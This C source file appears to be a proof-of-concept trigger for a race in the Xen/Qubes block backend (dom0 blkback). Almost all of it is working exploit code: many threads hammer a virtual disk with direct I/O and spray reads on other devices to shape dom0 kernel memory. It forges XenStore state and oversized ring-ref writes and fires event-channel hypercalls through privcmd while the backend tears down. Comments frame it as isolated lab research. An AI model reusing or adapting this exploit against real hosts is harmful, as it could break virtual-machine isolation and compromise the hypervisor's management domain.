#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/fs.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

/* H10-01 live trigger for the isolated AWS Qubes lab.
 * Target must be a disposable, read-only test VBD. Other devices are only
 * read with O_DIRECT to exercise dom0's normal blkback/LVM allocation path.
 */
#define IO_SIZE (1024UL * 1024UL)
#define TARGET_THREADS 24
#define SPRAY_THREADS 8
#define __HYPERVISOR_event_channel_op 32
#define EVTCHNOP_send 4

struct privcmd_hypercall {
    uint64_t op;
    uint64_t arg[5];
};
#define IOCTL_PRIVCMD_HYPERCALL \
    _IOC(_IOC_NONE, 'P', 0, sizeof(struct privcmd_hypercall))
struct evtchn_send_local {
    uint32_t port;
};

struct worker {
    const char *path;
    unsigned id;
    atomic_int *stop;
    uint64_t reads;
    uint64_t errors;
};

struct aux_worker {
    const char *vdev;
    atomic_int *stop;
    uint64_t iterations;
};

static uint64_t now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000 + (uint64_t)ts.tv_nsec / 1000000;
}

static void *reader(void *opaque)
{
    struct worker *w = opaque;
    unsigned char *buf = NULL;
    uint64_t size = 0, state = 0x9e3779b97f4a7c15ULL ^ w->id;
    int fd = open(w->path, O_RDONLY | O_DIRECT | O_CLOEXEC);

    if (fd < 0) {
        fprintf(stderr, "open(%s): %s\n", w->path, strerror(errno));
        w->errors++;
        return NULL;
    }
    if (ioctl(fd, BLKGETSIZE64, &size) < 0 || size < 2 * IO_SIZE) {
        fprintf(stderr, "size(%s): %s (%llu)\n", w->path, strerror(errno),
                (unsigned long long)size);
        close(fd);
        w->errors++;
        return NULL;
    }
    if (posix_memalign((void **)&buf, 4096, IO_SIZE) != 0) {
        close(fd);
        w->errors++;
        return NULL;
    }
    while (!atomic_load_explicit(w->stop, memory_order_relaxed)) {
        off_t off;
        ssize_t n;
        state ^= state << 7;
        state ^= state >> 9;
        state ^= state << 8;
        off = (off_t)((state % ((size - IO_SIZE) / 4096)) * 4096);
        n = pread(fd, buf, IO_SIZE, off);
        if (n == (ssize_t)IO_SIZE)
            w->reads++;
        else {
            w->errors++;
            if (atomic_load_explicit(w->stop, memory_order_relaxed))
                break;
            usleep(1000);
        }
    }
    free(buf);
    close(fd);
    return NULL;
}

static int read_port(const char *vdev, unsigned queue)
{
    char cmd[256];
    char out[64];
    FILE *fp;
    int port;
    int n = snprintf(cmd, sizeof(cmd),
                     "xenstore-read device/vbd/%s/queue-%u/event-channel",
                     vdev, queue);
    if (n < 0 || (size_t)n >= sizeof(cmd))
        return -1;
    fp = popen(cmd, "r");
    if (!fp)
        return -1;
    if (!fgets(out, sizeof(out), fp)) {
        pclose(fp);
        return -1;
    }
    pclose(fp);
    port = atoi(out);
    return port > 0 ? port : -1;
}

static void xs_write(const char *path, const char *value)
{
    pid_t pid = fork();
    if (pid == 0) {
        execl("/usr/bin/xenstore-write", "xenstore-write", path, value, (char *)NULL);
        _exit(127);
    }
    if (pid > 0)
        waitpid(pid, NULL, 0);
}

static void write_unknown(const char *vdev)
{
    char path[128];
    snprintf(path, sizeof(path), "device/vbd/%s/state", vdev);
    xs_write(path, "0");
}

static void *xenbus_reconnect_spray(void *opaque)
{
    struct aux_worker *w = opaque;
    char ring_ref[160], state[128];
    char invalid[1001];

    memset(invalid, 'A', 1000);
    invalid[1000] = '\0';
    snprintf(ring_ref, sizeof(ring_ref), "device/vbd/%s/queue-0/ring-ref", w->vdev);
    snprintf(state, sizeof(state), "device/vbd/%s/state", w->vdev);
    while (!atomic_load_explicit(w->stop, memory_order_relaxed)) {
        /* Exploit-research option: exercise frontend reconnect allocations.
         * Note: xenbus_vprintf uses a 4096-byte buffer, so that error path is
         * deliberately not treated as a kmalloc-1k reclaim candidate. */
        xs_write(ring_ref, invalid);
        xs_write(state, "6");
        xs_write(state, "4");
        w->iterations++;
        usleep(1000);
    }
    return NULL;
}

static void send_events(const int *ports, size_t nr_ports, unsigned duration_ms)
{
    struct evtchn_send_local send;
    struct privcmd_hypercall hc;
    uint64_t end = now_ms() + duration_ms;
    uint64_t sends = 0, errors = 0;
    int fd = open("/dev/xen/privcmd", O_RDWR | O_CLOEXEC);

    if (fd < 0) {
        fprintf(stderr, "EVENT_SEND unavailable: %s\n", strerror(errno));
        return;
    }
    memset(&hc, 0, sizeof(hc));
    hc.op = __HYPERVISOR_event_channel_op;
    hc.arg[0] = EVTCHNOP_send;
    hc.arg[1] = (uint64_t)(uintptr_t)&send;
    while (now_ms() < end) {
        size_t i;
        for (i = 0; i < nr_ports; i++) {
            if (ports[i] <= 0)
                continue;
            send.port = (uint32_t)ports[i];
            if (ioctl(fd, IOCTL_PRIVCMD_HYPERCALL, &hc) == 0)
                sends++;
            else
                errors++;
        }
        usleep(100);
    }
    printf("EVENT_SEND sends=%llu errors=%llu\n",
           (unsigned long long)sends, (unsigned long long)errors);
    close(fd);
}

int main(int argc, char **argv)
{
    pthread_t target[TARGET_THREADS];
    pthread_t aux_thread;
    pthread_t *spray = NULL;
    struct worker tw[TARGET_THREADS];
    struct worker *sw = NULL;
    struct aux_worker aux;
    atomic_int target_stop = 0, spray_stop = 0, aux_stop = 0;
    int ports[16];
    int nr_spray = argc - 4;
    int started_target = 0, started_spray = 0, aux_started = 0;
    int i, j;

    if (argc < 4 || strlen(argv[2]) > 10 || strspn(argv[2], "0123456789") != strlen(argv[2]) ||
        (strcmp(argv[3], "none") != 0 &&
         (strlen(argv[3]) > 10 || strspn(argv[3], "0123456789") != strlen(argv[3])))) {
        fprintf(stderr, "usage: %s TARGET_VBD TARGET_VDEV AUX_VDEV [SPRAY_VBD ...]\n", argv[0]);
        return 2;
    }
    memset(ports, 0, sizeof(ports));
    for (i = 0; i < 2; i++)
        ports[i] = read_port(argv[2], (unsigned)i);
    printf("CONFIG target=%s vdev=%s aux_vdev=%s ports=%d,%d spray_devices=%d\n",
           argv[1], argv[2], argv[3], ports[0], ports[1], nr_spray);
    fflush(stdout);

    if (nr_spray > 0) {
        spray = calloc((size_t)nr_spray * SPRAY_THREADS, sizeof(*spray));
        sw = calloc((size_t)nr_spray * SPRAY_THREADS, sizeof(*sw));
        if (!spray || !sw)
            return 2;
    }
    for (i = 0; i < nr_spray; i++) {
        for (j = 0; j < SPRAY_THREADS; j++) {
            int k = i * SPRAY_THREADS + j;
            sw[k].path = argv[i + 4];
            sw[k].id = (unsigned)k;
            sw[k].stop = &spray_stop;
            if (pthread_create(&spray[k], NULL, reader, &sw[k]) == 0)
                started_spray++;
        }
    }
    aux.vdev = argv[3];
    aux.stop = &aux_stop;
    aux.iterations = 0;
    if (strcmp(argv[3], "none") != 0) {
        if (pthread_create(&aux_thread, NULL, xenbus_reconnect_spray, &aux) != 0) {
            fprintf(stderr, "failed to start auxiliary XenStore spray\n");
            return 2;
        }
        aux_started = 1;
    }
    for (i = 0; i < TARGET_THREADS; i++) {
        tw[i].path = argv[1];
        tw[i].id = 0x100 + (unsigned)i;
        tw[i].stop = &target_stop;
        if (pthread_create(&target[i], NULL, reader, &tw[i]) == 0)
            started_target++;
    }
    printf("IO_STARTED target_threads=%d spray_threads=%d\n",
           started_target, started_spray);
    fflush(stdout);
    usleep(1500000);
    printf("TRIGGER_STATE_UNKNOWN ts_ms=%llu\n",
           (unsigned long long)now_ms());
    fflush(stdout);
    write_unknown(argv[2]);
    send_events(ports, 2, 6000);
    atomic_store(&aux_stop, 1);
    if (aux_started)
        pthread_join(aux_thread, NULL);
    printf("AUX_XENSTORE_SPRAY iterations=%llu\n",
           (unsigned long long)aux.iterations);
    atomic_store(&target_stop, 1);
    /* Do not join readers on the removed VBD: their last direct I/O can be
     * stuck in the kernel. exit_group below is sufficient for this PoC. */
    usleep(1000000);
    atomic_store(&spray_stop, 1);
    for (i = 0; i < started_spray; i++)
        pthread_join(spray[i], NULL);

    for (i = 0; i < TARGET_THREADS; i++)
        printf("TARGET worker=%d reads=%llu errors=%llu\n", i,
               (unsigned long long)tw[i].reads,
               (unsigned long long)tw[i].errors);
    for (i = 0; i < started_spray; i++)
        printf("SPRAY worker=%d dev=%s reads=%llu errors=%llu\n", i, sw[i].path,
               (unsigned long long)sw[i].reads,
               (unsigned long long)sw[i].errors);
    free(spray);
    free(sw);
    puts("TRIGGER_DONE");
    return 0;
}
